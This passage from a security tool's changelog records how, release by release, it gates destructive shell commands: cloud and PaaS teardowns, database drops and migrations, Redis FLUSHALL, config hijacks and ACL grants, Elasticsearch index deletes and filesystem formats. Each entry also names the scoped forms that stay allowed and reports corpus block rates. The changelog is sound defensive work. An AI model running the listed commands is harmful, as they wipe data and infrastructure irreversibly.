clusters.cluster.x-k8s.io spelling)
now gate, with dry-run forms still
allowed. The Rancher CLI whole-
resource teardowns now gate in
their --apply form: delete
provisioning-cluster, project,
namespace, and virtual-cluster,
app uninstall, and cluster
restore-etcd-snapshot. Rancher
mutating commands are dry-run/
apply, so the bare form (refused)
and --dry-run previews stay
allowed, as do scoped token
deletes and reads.

- Corpus: 2275/2275 attacks blocked
  (10 new), 0/2201 benign controls
  blocked (7 new).

## 0.21.256 - 2026-12-22

The Dokploy and Appwrite
whole-resource teardowns ran
ungated: dokploy application and
compose delete, project and
environment remove, and the six
database-service removes
(postgres, redis, mysql, mariadb,
mongo, libsql) now gate, as does
appwrite zero delete, bare or
through the appwrite-cli package
runner. Scoped forms stay allowed:
project reads, deploy/stop/start,
domain, port, and redirect
deletes, and zero status, list,
and console reads.

- Corpus: 2265/2265 attacks blocked
  (12 new), 0/2194 benign controls
  blocked (12 new).

## 0.21.255 - 2026-12-22

The Coolify CLI whole-resource
deletes ran ungated: coolify app
delete, database delete (which
also deletes configurations,
volumes, and connected networks
by default), and service delete
now gate, including behind the
global --context and --token
flags. Scoped forms stay allowed:
one preview, env var, storage, or
backup delete, context and
config-link deletes, and list
reads.

- Corpus: 2253/2253 attacks blocked
  (6 new), 0/2182 benign controls
  blocked (9 new).

## 0.21.254 - 2026-12-22

Two runner spellings hid gated
teardowns. Wrangler through a
package runner (npx, yarn, or
pnpm wrangler) gated only the
bucket, database, namespace, and
queue deletes; the Worker delete
and the Pages project, hyperdrive,
vectorize, and workflows deletes
now gate there too, while one
Pages deployment or secret delete
and list reads stay allowed.
Dokku's remote form, ssh -t
dokku@host apps:destroy, reached
the remote shell as a bare
subcommand with no dokku word;
when the ssh login user is dokku
(host, -l, or -o User=) the
remote words now analyze as a
dokku invocation, so app and
service destroys gate over ssh.
Dokku reads like apps:list and
config, and non-dokku hosts, stay
allowed.

- Corpus: 2247/2247 attacks blocked
  (10 new), 0/2173 benign controls
  blocked (6 new).

## 0.21.253 - 2026-12-22

The deploy-tool teardown family
was mostly gated already (Dokku
apps and service destroys, Kamal
app and accessory remove, cdk
destroy, serverless, sls, and
sst remove), but three spellings
ran ungated: top-level kamal
remove, which takes the app,
kamal-proxy, and accessory
containers off the servers and
logs out of the registry, kamal
proxy remove, and the CDK
Toolkit under its package name,
npx aws-cdk destroy. Kamal
global flags before the
subcommand (kamal -d production
app remove) also hid the remove
forms and are now skipped in
subcommand parsing. Deploy,
rollback, proxy boot, prune,
registry logout, and aws-cdk
deploy, diff, and ls stay
allowed.

- Corpus: 2237/2237 attacks blocked
  (11 new), 0/2167 benign controls
  blocked (9 new).

## 0.21.252 - 2026-12-22

Zone and org teardowns through
flarectl and the two cf clients
ran ungated: flarectl zone
delete (z alias) removes the
whole Cloudflare zone, the
Cloudflare cf zones and accounts
delete removes the zone or the
account with everything under
it, and Cloud Foundry cf
delete-org and delete-space take
every app and service inside,
delete-service the service
instance itself, and delete the
app. One DNS record delete, a
cache purge, one route delete,
stop, list and info reads, and
the cf --dry-run preview stay
allowed. Render blueprints have
no CLI delete (disconnect only,
services survive), so no gate
there.

- Corpus: 2226/2226 attacks blocked
  (9 new), 0/2158 benign controls
  blocked (11 new).

## 0.21.251 - 2026-12-22

OVHcloud's official CLI and the
Proxmox VE API shell both ran
ungated: ovhcloud cloud instance,
managed-kubernetes cluster and
node pool, managed-database,
managed-analytics, managed-
registry, and managed-rancher
deletes, loadbalancer and network
gateway deletes, and storage
block volume, file share, object
bucket, bucket bulk-delete, and
Swift container deletes, plus
pvesh delete on a qemu or lxc
guest path or a storage content
volume path. Reads, reboot, one
snapshot, one ssh key, one bucket
object, one database user, one
Proxmox user, and railway down
(latest deployment only, the
service survives) stay allowed.

- Corpus: 2217/2217 attacks blocked
  (19 new), 0/2147 benign controls
  blocked (12 new).

## 0.21.250 - 2026-12-22

The current Civo CLI spells its
teardowns delete, not remove:
kubernetes, k8s, and k3s cluster
delete, instance delete and rm,
objectstore and volume delete,
and domain remove with every DNS
record all ran ungated. The same
pass gates Fly orgs delete and
litefs-cloud clusters destroy,
Linode object-storage buckets
delete, obj rb, and object-storage
cancel, and Scaleway object
bucket delete with all content.
Reads, reboot, one org member,
one object, and bucket CORS
config stay allowed.

- Corpus: 2198/2198 attacks blocked
  (16 new), 0/2135 benign controls
  blocked (11 new).

## 0.21.249 - 2026-12-22

Package-runner spellings hid the
PaaS project and site teardowns:
vercel project rm, netlify
sites:delete, supabase projects
delete, firebase Firestore
database and all-collections
deletes, wrangler bucket, d1,
kv namespace, and queue deletes,
surge teardown, heroku
apps:destroy, hasura metadata
clear, and railway delete all
ran ungated behind npx, bunx,
pnpm dlx, and yarn dlx,
including the netlify-cli,
firebase-tools, and @railway/cli
package names. Reads and scoped
forms stay allowed: project and
site list, one env var or
variable delete, one Firestore
path, and metadata export.

- Corpus: 2182/2182 attacks blocked
  (17 new), 0/2124 benign controls
  blocked (12 new).

## 0.21.248 - 2026-12-22

Wrapper spellings hid managed
database teardowns: wp db clean
drops every prefixed table, and
the neonctl, turso, supabase, and
wp teardowns ran ungated behind
package runners (npx, bunx, pnpm
dlx, yarn dlx, version pins like
prisma@latest) and the php
wp-cli.phar spelling. Reads and
scoped forms stay allowed:
projects and db list, db
export/tables, site list, and one
named plugin delete.

- Corpus: 2165/2165 attacks blocked
  (15 new), 0/2112 benign controls
  blocked (9 new).

## 0.21.247 - 2026-12-22

Magento whole-store teardown was
allowed: setup:uninstall drops the
database back to vanilla, removes
the deployment config, and clears
the var directories, setup:rollback
deletes the current code, media, or
database before restoring over it,
and module:uninstall --remove-data
drops the named module's schema and
data with it, through the php
bin/magento wrapper as well.
setup:upgrade, setup:backup, cache
forms, and a module:uninstall
without --remove-data, which keeps
the module's data, stay allowed.

- Corpus: 2150/2150 attacks blocked
  (9 new), 0/2103 benign controls
  blocked (7 new).

## 0.21.246 - 2026-12-22

Headscale, FoundationDB, and
Tencent Cloud whole-store deletes
were allowed: headscale users
delete and rm remove a user with
its keys, --with-nodes takes its
nodes too, and the old users
destroy spelling is the same
teardown, fdbcli clearrange is a
bulk range clear with no prompt
and the full-range forms wipe the
user keyspace, and tccli database
instance teardown actions
(Destroy, Delete, and Terminate
DBInstance, DestroyHourDBInstance,
DeleteDB, DeleteClusterDatabase)
delete the instance data
unrecoverably. One headscale node
delete, user listing and creation,
a single fdbcli clear, get, and
getrange, and tccli Describe and
create forms stay allowed.

- Corpus: 2141/2141 attacks blocked
  (13 new), 0/2096 benign controls
  blocked (12 new).

## 0.21.245 - 2026-12-22

NATS, Databricks, gopass, and OCI
whole-store deletes were allowed:
nats stream delete/remove, kv
delete/del naming only a bucket,
and object/obj delete/del naming
only a bucket take every message
or object in the store (the rm and
purge spellings were already
gated), databricks clusters
permanent-delete removes a cluster
for good, jobs delete removes a
job definition and its run
history, bundle destroy tears down
every deployed bundle resource,
gopass rm/remove/delete
--recursive deletes a whole
secret tree like pass, and oci db
database and pluggable-database
delete remove the database itself.
One KV key or object delete, nats
reads and consumer forms,
databricks clusters delete (which
only terminates), listing,
cancel-run, bundle deploy and
validate, a single workspace
object delete, one gopass secret
delete, and oci get, list, and one
backup delete stay allowed.

- Corpus: 2128/2128 attacks blocked
  (17 new), 0/2084 benign controls
  blocked (23 new).

## 0.21.244 - 2026-12-22

Drush, Hasura, and Craft CMS
whole-store wipes were allowed:
drush site:install and its
si/sin/site-install aliases drop
and recreate every table in the
target database, drush sql:sync
copies a source database over
the target, hasura metadata
clear (md/reset aliases)
irreversibly clears all engine
metadata, hasura metadata apply
completely replaces it with the
local files, craft db/restore
restores a backup over the
database, and craft
db/drop-all-tables drops every
table. Drush sql:dump, status,
and updatedb, hasura metadata
export, reload, diff, and an
apply dry run, and craft
db/backup, elements/restore, and
migrate/all stay allowed.

- Corpus: 2111/2111 attacks blocked
  (17 new), 0/2061 benign controls
  blocked (12 new).

## 0.21.243 - 2026-12-22

Headless CMS whole-store wipes
were allowed: strapi import
deletes all existing data,
database and uploads included,
before importing the archive,
strapi transfer --force replaces
the destination data groups with
the destructive prompts answered
yes, contentful space delete
removes the space and all its
content, contentful space
environment delete removes the
whole environment, and directus
schema apply --yes applies the
snapshot diff with no prompt,
deleting collections and fields
the snapshot lacks along with
their data. Strapi export, a
plain strapi transfer, contentful
space list, export, and use, a
plain directus schema apply,
--dry-run, schema snapshot, and
database migrate stay allowed.

- Corpus: 2094/2094 attacks blocked
  (12 new), 0/2049 benign controls
  blocked (10 new).

## 0.21.242 - 2026-12-22

Payload, Drizzle Kit, Telepresence,
and mirrord whole-store teardowns
were allowed: payload
migrate:fresh clears the database
and reruns every migration,
migrate:refresh rolls back every
completed migration and reruns
them, migrate:reset rolls back
all of them, drizzle-kit push
--force auto-accepts every
data-loss statement with no
prompt, telepresence uninstall
--all-agents removes every
traffic-agent in the namespace,
telepresence helm uninstall
removes the traffic-manager plus
all its agents, and mirrord
operator session kill-all
forcefully stops every operator
session in the cluster. Plain
payload migrate, migrate:create,
migrate:down, migrate:status, a
plain drizzle-kit push, generate,
migrate, one named telepresence
workload uninstall, leave, quit,
helm install, mirrord operator
status, and killing one mirrord
session by id stay allowed.

- Corpus: 2082/2082 attacks blocked
  (12 new), 0/2039 benign controls
  blocked (14 new).

## 0.21.241 - 2026-12-22

Garden and Keystone whole-store
teardowns were allowed: garden
cleanup namespace (alias ns)
cleans up everything deployed in
the environment and resets it,
garden cleanup deploy with no
names deletes every deployed
service in the project, and
Keystone passes Prisma through as
keystone prisma, so migrate reset
and db push --force-reset or
--accept-data-loss hid one word
deeper there. A named garden
cleanup deploy, garden deploy,
cleanup remote-variables, a plain
keystone prisma db push, migrate
deploy, one named devpod
workspace delete, and one named
gh release delete stay allowed.

- Corpus: 2070/2070 attacks blocked
  (12 new), 0/2025 benign controls
  blocked (10 new).

## 0.21.240 - 2026-12-22

Dev-environment whole-store
teardowns were allowed: tilt
down --delete-namespaces and
--delete-volumes take what plain
tilt down keeps, devspace purge
with no --deployments selector
removes every deployment, okteto
destroy --all takes every
environment in the namespace and
--volumes/-v and --dependencies
take the persistent volumes and
dependency repos plain destroy
keeps, kapp delete removes every
resource of the named app like
the gated helm uninstall, prisma
db push --force-reset resets the
database before the push and
--accept-data-loss drops the
columns and tables the schema no
longer names, and wp plugin/theme
delete --all removes every plugin
or every theme except the active
one. Plain tilt down, a named
devspace purge, plain okteto
destroy, a plain prisma db push,
one named plugin or theme, and
kapp inspect/list/deploy stay
allowed.

- Corpus: 2058/2058 attacks blocked
  (19 new), 0/2015 benign controls
  blocked (18 new).

## 0.21.239 - 2026-12-22

Managed whole-resource deletes
were allowed: avn service
terminate hid behind the global
--project flag (power-off and
list stay allowed, and project
delete only takes an empty
project), ccloud cluster delete
removes a CockroachDB Cloud
cluster with all of its data,
ibmcloud ce/code-engine project
delete removes a Code Engine
project with everything in it
and resource reclamation-delete
hard-deletes a soft-deleted
instance past recovery (list,
get, reclamations, and restore
stay allowed), vultr-cli
bare-metal delete permanently
removes the server like the
gated instance delete, and
zookeeper-shell deleteall/rmr
removes a znode subtree like
the gated zkCli form (ls and
one named znode delete stay
allowed).

- Corpus: 2039/2039 attacks blocked
  (11 new), 0/1997 benign controls
  blocked (13 new).

## 0.21.238 - 2026-12-22

All-form store deletes were
allowed: crictl rmi --all/-a
removes every image on the node
(--prune only takes unused images
and stays allowed), docker buildx
rm --all-inactive removes every
inactive builder with its local
cache (one named builder stays
allowed; buildx rm has no --all
form), podman network rm
--force/-f stops and removes every
container using the named network
(a plain named network rm stays
allowed), mariadb-admin drop
deletes the named database with
all its tables like the gated
mysqladmin form (the unique-prefix
dr spelling counts for both),
vault token revoke -mode path
deletes every token created from
the auth path prefix, children
included (-mode orphan, -self, and
lookup stay allowed), s5cmd rm
with a bucket-root wildcard
deletes every object in the bucket
(one named object and a prefix
wildcard below the root stay
allowed), and targetcli
clearconfig confirm=true clears
the entire local iSCSI target
configuration (without confirm it
refuses and stays allowed).

- Corpus: 2028/2028 attacks blocked
  (17 new), 0/1984 benign controls
  blocked (17 new).

## 0.21.237 - 2026-12-22

Whole-workspace and all-runner
removals were allowed: a Databricks
workspace delete/rm --recursive/-r
on a root path (/, /Workspace,
/Shared, /Users, /Repos, /Volumes)
removes every notebook and folder
under it, fs rm -r on the DBFS
root, /Volumes, or /mnt empties
the store, and gitlab-runner
unregister --all-runners
unregisters every attached runner
with no undo. A named folder
recursive delete, a non-recursive
delete, listing, one named runner,
verify --delete, and timestamp-
scoped airflow db clean retention
maintenance stay allowed.

- Corpus: 2011/2011 attacks blocked
  (13 new), 0/1967 benign controls
  blocked (13 new).

## 0.21.236 - 2026-12-22

Whole-store removals were allowed:
podman pod rm --all/-a removes every
pod and its containers and secret
rm --all/-a removes every stored
secret (one named pod or secret and
listing stay allowed; network rm has
no --all form), tea repos delete
removes a whole Gitea repository
like the gh/glab forms, the
mongodb-atlas long binary name now
trips the same cluster/project
delete gate as atlas, a bulk dagster
asset wipe with no asset key or
--select and dagster-daemon wipe
clear the event-log indexes and
heartbeats, and memcached-tool
flush_all empties the whole cache
(stats/display stay allowed).

- Corpus: 1998/1998 attacks blocked
  (13 new), 0/1954 benign controls
  blocked (13 new).

## 0.21.235 - 2026-12-22

Whole-store prunes and project
deletes were allowed: podman system
prune --all/-a recursively removes
unused pods, containers, images,
networks, and volume data (the
docker/nerdctl --all form never
touches volumes and stays allowed),
buildah prune --all/-a removes every
local image without a container, and
incus/lxc project delete takes
everything in the project. Boolean
spellings of the etcd/consul range
deletes (--prefix=true,
--from-key=true, -recurse=true,
--recurse) now trip too, an explicit
=false stays allowed, and the conda
-d dry run no longer false-positives.
Plain buildah prune, rmi --prune,
project reads, and kv reads stay
allowed.

- Corpus: 1985/1985 attacks blocked
  (12 new), 0/1941 benign controls
  blocked (12 new).

## 0.21.234 - 2026-12-22

Mass system-package removal was
allowed: FreeBSD pkg delete -a/--all
deletes every installed package
(-fa also removes pkg itself),
OpenBSD pkg_delete -X deletes
everything except the packages named
after it, MacPorts port uninstall
installed/active uninstalls the whole
installed set, nix profile remove
--all removes every package in the
profile, and kind delete clusters
--all tears down every local cluster.
One package or port, the pkg dry-run
preview, MacPorts inactive/leaves
cleanup, and read forms stay allowed.

- Corpus: 1973/1973 attacks blocked
  (13 new), 0/1929 benign controls
  blocked (12 new).

## 0.21.233 - 2026-12-22

Mass package and toolchain removal
was allowed: choco uninstall all is
Chocolatey's keyword for every
package, scoop uninstall scoop
removes Scoop and everything
installed with it, dotnet workload
clean --all removes every workload
pack, dotnet-core-uninstall remove
--all removes every SDK or runtime,
and gh codespace/cache delete --all
wipe every codespace or Actions
cache. One package (including
--all-versions of one package), plain
workload clean, --all-but/--all-below,
the dry-run/whatif previews, and one
codespace or cache stay allowed.

- Corpus: 1960/1960 attacks blocked
  (15 new), 0/1917 benign controls
  blocked (19 new).

## 0.21.232 - 2026-12-22

Whole-toolchain self-removal was
allowed: mise implode (including
--config and the -C/--yes spellings)
and rvm implode/seppuku remove the
manager plus every installed tool or
Ruby, rustup self uninstall removes
rustup and every toolchain, and pipx
uninstall-all plus uv tool/python
uninstall --all remove every installed
application or managed Python. One
tool, version, or toolchain removal
and the mise implode dry run
(--dry-run/-n) stay allowed.

- Corpus: 1945/1945 attacks blocked
  (16 new), 0/1898 benign controls
  blocked (16 new).

## 0.21.231 - 2026-12-22

Whole-tenant and whole-environment
wipes were allowed: vault namespace
delete and consul namespace/partition
delete remove every secret, service,
and policy under the tenant, conda,
mamba, and micromamba env remove and
remove/uninstall --all delete the
environment itself, mise uninstall
--all (and plugins uninstall --all)
removes every installed tool version,
and sanity datasets/dataset delete,
including the npx sanity@latest
spelling, removes every document in
the dataset. Namespace lock/read/list,
one package, one tool version or
plugin, one document, and dry runs
stay allowed.

- Corpus: 1929/1929 attacks blocked
  (17 new), 0/1882 benign controls
  blocked (17 new).

## 0.21.230 - 2026-12-22

Whole-database wipes through the
framework and Rust ORMs were
allowed: dotnet ef database drop
(--dry-run stays allowed), Symfony
Doctrine database/schema drop with
--force (the would-drop print stays
allowed), diesel database
reset/drop, sqlx database
drop/reset including the cargo sqlx
spelling, sea-orm-cli migrate
fresh/refresh/reset, MikroORM
migration:fresh and schema:drop/
schema:fresh with --run (--dump
stays allowed) plus migration:down
--to 0, Yii migrate/fresh and
migrate/down all, and Adonis
migration:fresh/reset plus
migration:rollback --batch=0.
One-step rollbacks and
migrate/status forms stay allowed.

- Corpus: 1912/1912 attacks blocked
  (26 new), 0/1865 benign controls
  blocked (24 new).

## 0.21.229 - 2026-12-22

Filesystem-format spellings and
whole-history wipes were allowed:
mke2fs, mkdosfs, mkntfs, and mkswap
write over the device like mkfs
(the -n dry runs stay allowed),
dagster run wipe and schedule wipe
eliminate run and schedule history,
hdfs/hadoop namenode -format
replaces the NameNode namespace,
wp site delete drops the subsite
tables (--keep-tables stays
allowed), and pm2 delete all and
pm2 kill take every managed
process. Reads, one run or app
delete, stop/restart all, and
reversible site archive stay
allowed.

- Corpus: 1886/1886 attacks blocked
  (17 new), 0/1841 benign controls
  blocked (19 new).

## 0.21.228 - 2026-12-22

Docker Swarm teardown was allowed:
stack rm (remove/down) takes every
service, network, and secret the
stack owns, service rm (remove)
takes the whole service and all its
tasks, and swarm leave --force is
the manager form that can end the
swarm itself. Reads, deploy, scale,
update --force (a restart), a plain
worker swarm leave, and one
secret/config/node removal stay
allowed.

- Corpus: 1869/1869 attacks blocked
  (12 new), 0/1822 benign controls
  blocked (12 new).

## 0.21.227 - 2026-12-22

Object-storage bulk deletes on the
clients the tables missed were
allowed: an OCI object bulk-delete
(and bulk-delete-versions) empties a
bucket by default, Tencent coscli and
Huawei obsutil recursive rm delete a
whole prefix (coscli rb removes the
bucket), Qiniu qshell batchdelete
deletes every listed key, and Ceph
radosgw-admin bucket rm removes the
bucket (with --purge-objects, its
contents) while user/account rm with
--purge-data purges every bucket the
identity owns. A dry-run bulk-delete,
one named object, a plain user
removal, and reads stay allowed.

- Corpus: 1857/1857 attacks blocked
  (16 new), 0/1810 benign controls
  blocked (16 new).

## 0.21.226 - 2026-12-22

PaaS data-service teardown spellings
the tables missed were allowed: a
Railway service delete (remove/rm
aliases) takes the service and its
attached data, Heroku addons:destroy
permanently deletes the add-on
resource itself (a database or cache,
unlike addons:detach, which only
unlinks it) and redis:flushall empties
the key-value store like FLUSHALL, a
Turso group destroy deletes every
database in the group (db destroy was
already gated), and a recursive
Supabase storage rm empties a bucket
prefix like gsutil rm -r. Reads,
detach, one storage object, and one
Railway variable delete stay allowed.

- Corpus: 1841/1841 attacks blocked
  (15 new), 0/1794 benign controls
  blocked (15 new).

## 0.21.225 - 2026-12-22

PaaS and CMS teardown spellings the
tables missed were allowed: a Dokku
service plugin destroy takes the
datastore itself (apps:destroy was
already gated), Kamal app and
accessory remove tear the deployment
off its servers, the grouped b2
bucket delete is delete-bucket under
its new name, Amplify delete and env
remove and Architect destroy remove
the backend resources, and wp db
drop/reset, wp site empty, and drush
sql drop empty the site database.
Reads, unlink, boot, prune, one b2
file or wp post delete, and sql dump
stay allowed.

- Corpus: 1826/1826 attacks blocked
  (15 new), 0/1779 benign controls
  blocked (15 new).

## 0.21.224 - 2026-12-22

The next tier of provider CLIs named
the same teardown differently and was
allowed: civo instance, volume, and
kubernetes remove, exo compute instance
delete, and upctl server, storage, and
database delete each remove the
resource itself, like the scw and
openstack forms. Robocopy /MIR and
/PURGE delete every destination file
the source lacks, the rsync --delete
shape on Windows, and BFG
--delete-files/--delete-folders rewrite
history to erase the named paths, like
git filter-repo. Reads, a scoped
firewall remove, a plain robocopy copy,
robocopy /MIR /L listing, and
bfg --version stay allowed.

- Corpus: 1811/1811 attacks blocked
  (12 new), 0/1764 benign controls
  blocked (10 new).

## 0.21.223 - 2026-12-22

OpenStack whole-resource teardown
beyond the server, volume, network,
and container forms already gated was
allowed: image, project, stack,
database instance, share, and cluster
delete each remove the resource
itself, like the az image, neonctl
project, cloudformation stack, and
EKS cluster forms. Scoped config
stays allowed: one user, keypair, or
router delete, one Airflow connection
delete, and list/show reads.

- Corpus: 1799/1799 attacks blocked
  (8 new), 0/1754 benign controls
  blocked (10 new).

## 0.21.222 - 2026-12-22

CephFS, ESXi host-local, and Proxmox
Backup teardown were allowed while
their equivalents were gated: ceph fs
volume rm and subvolume rm delete the
filesystem or subvolume with its data,
ceph osd destroy tears down the OSD,
vim-cmd vmsvc/destroy deletes the guest
with its files, snapshot.removeall
takes every snapshot, and PBS snapshot
forget and prune remove backup history
like borg delete and prune. Scoped
forms stay allowed: volume and
subvolume listing, osd out, getallvms,
power.off, unregister (inventory only),
one named snapshot remove, esxcli vm
process kill (hard power-off, no file
deletion), snapshot list, and prune
--dry-run.

- Corpus: 1791/1791 attacks blocked
  (11 new), 0/1744 benign controls
  blocked (11 new).

## 0.21.221 - 2026-12-22

vSphere, OpenNebula, and HDFS teardown
were allowed while their hypervisor
equivalents were gated: govc vm.destroy
powers off and deletes the guest with
its disks, object and pool destroy and
host.remove take out the inventory
object, disk and volume rm delete the
storage, snapshot.remove with a star
removes every snapshot, and onevm and
onehost delete remove the machine or
host. Recursive HDFS delete (-rm -r,
-rm -R, and the deprecated -rmr, with
or without -skipTrash) walked the
whole tree while recursive local
delete was gated. Scoped forms stay
allowed: vm.info, vm.power -off, one
named snapshot remove or create, a
single datastore.rm object, onevm
list and show, one named HDFS file
delete, recursive list and chmod,
uploads, and moves.

- Corpus: 1780/1780 attacks blocked
  (15 new), 0/1733 benign controls
  blocked (17 new).

## 0.21.220 - 2026-12-22

Windows admin teardown, whole-project
deletion, and storage-device removal
were allowed while their equivalents
were gated: schtasks /delete removes
the scheduled job, reg delete removes
a registry key tree, net user and
net localgroup /delete remove the
account or its admin membership,
firebase projects:delete removes the
whole project beside the Firestore
and Hosting deletes already gated,
and btrfs device remove takes a device
out of the filesystem beside the
subvolume delete. Names match
case-insensitively with .exe suffixes.
Scoped forms stay allowed: task
query, create, and disable, registry
query, add, and export, account and
group reads and adds, project list,
and btrfs device add and usage.

- Corpus: 1765/1765 attacks blocked
  (14 new), 0/1716 benign controls
  blocked (16 new).

## 0.21.219 - 2026-12-21

Registry yank, identity teardown, and
host network kill switches were allowed
while their equivalents were gated:
cargo yank and gem yank pull a published
version out from under downstream pins
(the npm unpublish shape), nomad
namespace delete and keytool entry
delete destroy access and signing keys
with no undo, passwd -d leaves an
account passwordless, and link down,
networking off, and firewalld panic
mode cut the host off the network.
Scoped forms stay allowed: cargo yank
--undo, bare --help, namespace and
token list/read, key generation,
password status, link up, and
networking on.

- Corpus: 1751/1751 attacks blocked
  (14 new), 0/1700 benign controls
  blocked (21 new).

## 0.21.218 - 2026-12-21

Kafka admin scripts beyond topic delete,
Vault raft state destruction, recursive
chmod lockout, and Swift container
delete were allowed while their
equivalents were gated: kafka-delete-
records truncates partitions to an
offset, kafka-consumer-groups --delete
drops committed offsets, kafka-streams-
application-reset deletes internal
topics and offsets, kafka-acls --delete
removes the access rules, vault operator
raft snapshot restore overwrites cluster
state and remove-peer drops a node,
chmod -R 000 on a system root or home
directory locks every account out of the
tree, and swift delete on a container
(or --all) plus openstack container
delete remove every object in it. Scoped
forms stay allowed: list and describe,
one config setting, a streams reset dry
run, snapshot save, list-peers, 000 on a
project directory, and deleting named
objects.

- Corpus: 1737/1737 attacks blocked
  (14 new), 0/1679 benign controls
  blocked (15 new).

## 0.21.217 - 2026-12-21

Whole-database and whole-topic
teardown through four managed
platform CLIs was allowed while
their equivalents were gated:
MongoDB Atlas clusters delete and
projects delete, Confluent kafka
topic delete, kafka cluster delete,
and environment delete (kafka-topics
--delete and rpk topic delete were
already gated), helmfile destroy
and delete, which uninstall every
release in the state file (helm
uninstall was already gated), and
skaffold delete, which removes
every deployed resource. All now
trip infra_destroy, with global
profile, context, and file flags
skipped. Reads, cluster pause,
helmfile sync, diff, list, and
template, skaffold run, dev, and
render, and a skaffold delete dry
run stay allowed.

- Corpus: 1723/1723 attacks blocked
  (15 new), 0/1664 benign controls
  blocked (16 new).

## 0.21.216 - 2026-12-21

Whole-queue and bulk-workflow purges
were allowed while their equivalents
were gated: celery purge and control
discard_all delete every waiting task,
artisan queue:clear and queue:flush
empty a queue or the failed jobs,
rq empty removes every job in the
named queues or all of them, and a
temporal workflow cancel, terminate,
or delete with a visibility query is
a batch job over every matching
execution (the tctl batch start
spelling counts too). The rails
table-emptying forms db:purge,
db:truncate_all, db:seed:replant,
db:migrate:reset, db:setup, and
db:migrate VERSION=0 joined the
already gated drop and reset. All now
trip infra_destroy, with global
connection flags skipped. Scoped
forms stay allowed: one workflow by
id, one revoked celery task, reads,
worker starts, queue retry, a bulk
workflow reset, and plain db:migrate
or db:seed.

- Corpus: 1708/1708 attacks blocked
  (18 new), 0/1648 benign controls
  blocked (18 new).

## 0.21.215 - 2026-12-21

Whole-object wipes through four more
admin CLIs were allowed while their
equivalents were gated: nodetool
truncate empties a Cassandra table
cluster-wide (cqlsh TRUNCATE was
already judged), solr delete removes
a collection or core (the HTTP form
was already covered), rabbitmqctl
reset and force_reset return a node
to a virgin state with every vhost,
queue, and user gone, and airflow db
reset burns down the metadata
database. All now trip infra_destroy,
with global connection flags skipped.
Scoped forms stay allowed: nodetool
drain and compact, solr create,
status, and restart, rabbitmqctl
status, list_queues, one user delete,
and stop_app, airflow db migrate and
check, and one DAG delete.

- Corpus: 1690/1690 attacks blocked
  (12 new), 0/1630 benign controls
  blocked (12 new).

## 0.21.214 - 2026-12-21

Whole-object wipes through four more
data-system shells were allowed while
their equivalents were gated: snowsql
DROP (the other SQL clients were already
judged), ZooKeeper zkCli deleteall/rmr
recursive znode deletion, Redpanda rpk
topic delete (next to kafka-topics and
pulsar-admin), and HBase shell truncate,
truncate_preserve, drop, and drop_all on
stdin or in a herestring. All now trip
sql_drop or infra_destroy. Scoped forms
stay allowed: one named znode delete,
topic create/list/describe, HBase scan,
count, disable alone, and deleteall with
a row key.

- Corpus: 1678/1678 attacks blocked
  (12 new), 0/1618 benign controls
  blocked (12 new).

## 0.21.213 - 2026-12-21

Whole-database wipes through the migration
tools the first pass missed were allowed:
artisan migrate:fresh, migrate:refresh,
migrate:reset, and db:wipe drop or roll
back every table, mix ecto.drop and
ecto.reset drop the repo database,
sequelize db:drop and db:migrate:undo:all,
knex migrate:rollback --all, typeorm
schema:drop, flyway clean, liquibase
drop-all, golang-migrate drop, dbmate
drop, atlas schema clean, and goose reset
or down-to 0. The pnpm and yarn wrappers
also hid the already-gated prisma and knex
forms. All now trip infra_destroy.
One-step rollbacks, plain knex rollback of
the last batch, migrate/status/info forms,
seed undo, goose down, and atlas --dry-run
stay allowed.

- Corpus: 1666/1666 attacks blocked
  (20 new), 0/1606 benign controls
  blocked (20 new).

## 0.21.212 - 2026-12-21

Redis ACL and function abuse forms were
allowed: ACL SETUSER with a nopass,
all-keys, or all-commands grant (or the
dangerous/admin categories) hands out an
unauthenticated or unrestricted login,
FUNCTION FLUSH deletes every loaded
library at once, FUNCTION LOAD REPLACE
overwrites an existing library's code, and
MODULE LOAD runs native code inside the
server process. All now trip
infra_destroy, on stdin and in a
herestring too. Scoped provisioning (one
user, a key pattern, named commands), ACL
reads, one FUNCTION DELETE or DELUSER,
SCRIPT FLUSH (cache only), and MODULE
LIST stay allowed.

- Corpus: 1646/1646 attacks blocked
  (12 new), 0/1586 benign controls
  blocked (12 new).

## 0.21.211 - 2026-12-21

Redis server crash and config hijack forms
were allowed: DEBUG SEGFAULT and DEBUG
PANIC crash the server outright, CONFIG SET
dir or dbfilename hijacks where the next
BGSAVE writes, an empty requirepass or save
value strips auth or persistence, and
protected-mode no drops the loopback guard.
All now trip infra_destroy, on stdin and in
a herestring too. DEBUG OBJECT, CONFIG
GET/REWRITE, tuning sets, setting a
password or a save schedule, systemctl mask
(routine and reversible), and vssadmin
resize to UNBOUNDED stay allowed.

- Corpus: 1634/1634 attacks blocked
  (12 new), 0/1574 benign controls
  blocked (12 new).

## 0.21.210 - 2026-12-21

Search and vector database wipes over HTTP
were allowed: dropping a Qdrant or Typesense
collection, a Meilisearch, Pinecone, or
Algolia index (or clearing one), a Weaviate
class, a Chroma collection, or a Milvus
collection, a Solr collection delete, core
unload deleting the index, or delete-every-
document update, a CouchDB database delete,
an ArangoDB database or collection delete or
truncate, and a Dgraph drop_all alter now
trip infra_destroy. Each form needs a
database-shaped host or a specific endpoint,
so a generic REST DELETE, one document, a
scoped delete query, and reads stay allowed.

- Corpus: 1622/1622 attacks blocked
  (15 new), 0/1562 benign controls
  blocked (15 new).

## 0.21.209 - 2026-12-21

Cache wipes beyond redis-cli argv were
allowed: FLUSHALL and FLUSHDB on valkey-cli
and keydb-cli, a flush piped on stdin or in
a herestring, a flush inside an EVAL script,
SHUTDOWN NOSAVE, memflush, flush_all piped
to a raw socket tool, and a scan of every
key piped into xargs DEL or UNLINK now trip
infra_destroy. Reads, one-key DEL, a key
named flushall, SHUTDOWN SAVE, BGSAVE, and
a prefixed scan pattern stay allowed.

- Corpus: 1607/1607 attacks blocked
  (14 new), 0/1547 benign controls
  blocked (14 new).

## 0.21.208 - 2026-12-21

Elasticsearch and OpenSearch wipes over
HTTP were allowed: DELETE /<index> on an
Elasticsearch-shaped host (port 9200, a
managed suffix, or an elasticsearch or
opensearch host label), DELETE /_all and
/_data_stream/<name>, and _delete_by_query
or _update_by_query with a match_all body
now trip infra_destroy, across curl, wget,
and httpie spellings. A generic REST DELETE
with no Elasticsearch shape stays allowed,
as do one document (_doc/<id>), a scoped
query, _close, and template, policy, and
alias config deletes.

- Corpus: 1593/1593 attacks blocked
  (12 new), 0/1533 benign controls
  blocked (12 new).

## 0.21.207 - 2026-12-21

Mongo collection wipes were allowed while
